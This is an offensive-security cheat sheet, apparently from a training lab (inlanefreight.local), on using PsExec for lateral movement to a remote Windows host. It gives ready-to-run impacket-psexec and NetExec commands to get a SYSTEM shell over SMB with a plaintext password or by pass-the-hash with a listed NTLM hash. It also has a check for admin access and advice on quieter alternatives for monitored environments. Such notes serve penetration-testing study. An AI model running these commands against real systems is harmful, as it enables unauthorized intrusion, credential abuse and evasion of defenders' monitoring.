# 05 — PsExec
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LATERAL_HUB]]

> [!TLDR]
> **WHEN:** You hold local-admin creds (or NTLM hash) on a target and want a SYSTEM shell over SMB/445.
>
> **FLOW:** CONFIRM ADMIN → PSEXEC → SYSTEM SHELL
>
> **PRIMARY CHECKS:** `nxc smb <t> -u .. -p .. ` shows `(Pwn3d!)` → admin
>
> **GOAL:** Get an interactive SYSTEM shell on a remote Windows host.

## WHEN
Local-admin rights on the target (password or hash). Confirm first:
```bash
nxc smb 172.16.5.25 -u forend -p Klmcargo2        # look for (Pwn3d!)
```

## CHECK
PsExec needs: admin rights, the `ADMIN$` share writable, and SMB reachable. It **creates a service → very noisy / logged** (Event ID 7045).

## COMMAND
```bash
# Password auth
impacket-psexec inlanefreight.local/forend:Klmcargo2@172.16.5.25

# Pass-the-Hash
impacket-psexec inlanefreight.local/forend@172.16.5.25 -hashes :2b576acbe6bcfda7294d6bd18041b8fe
```

## OUTPUT
An interactive shell running as **NT AUTHORITY\SYSTEM** on the target.

## NEXT
- Dump local secrets → [[🪟 06_Windows_Credentials]]
- Reuse creds onward → [[🍘 CrackMapExec-Flow]]

## ALTERNATIVE
> [!WARNING]
> PsExec is the loudest option. Prefer **[[🧙‍♂️ 04_WMIexec]]** (no service) or **smbexec** in monitored environments. NetExec can run the same PtH: `nxc smb 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe -x whoami`.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LATERAL_HUB]]  ·  Manual home → [[README]]

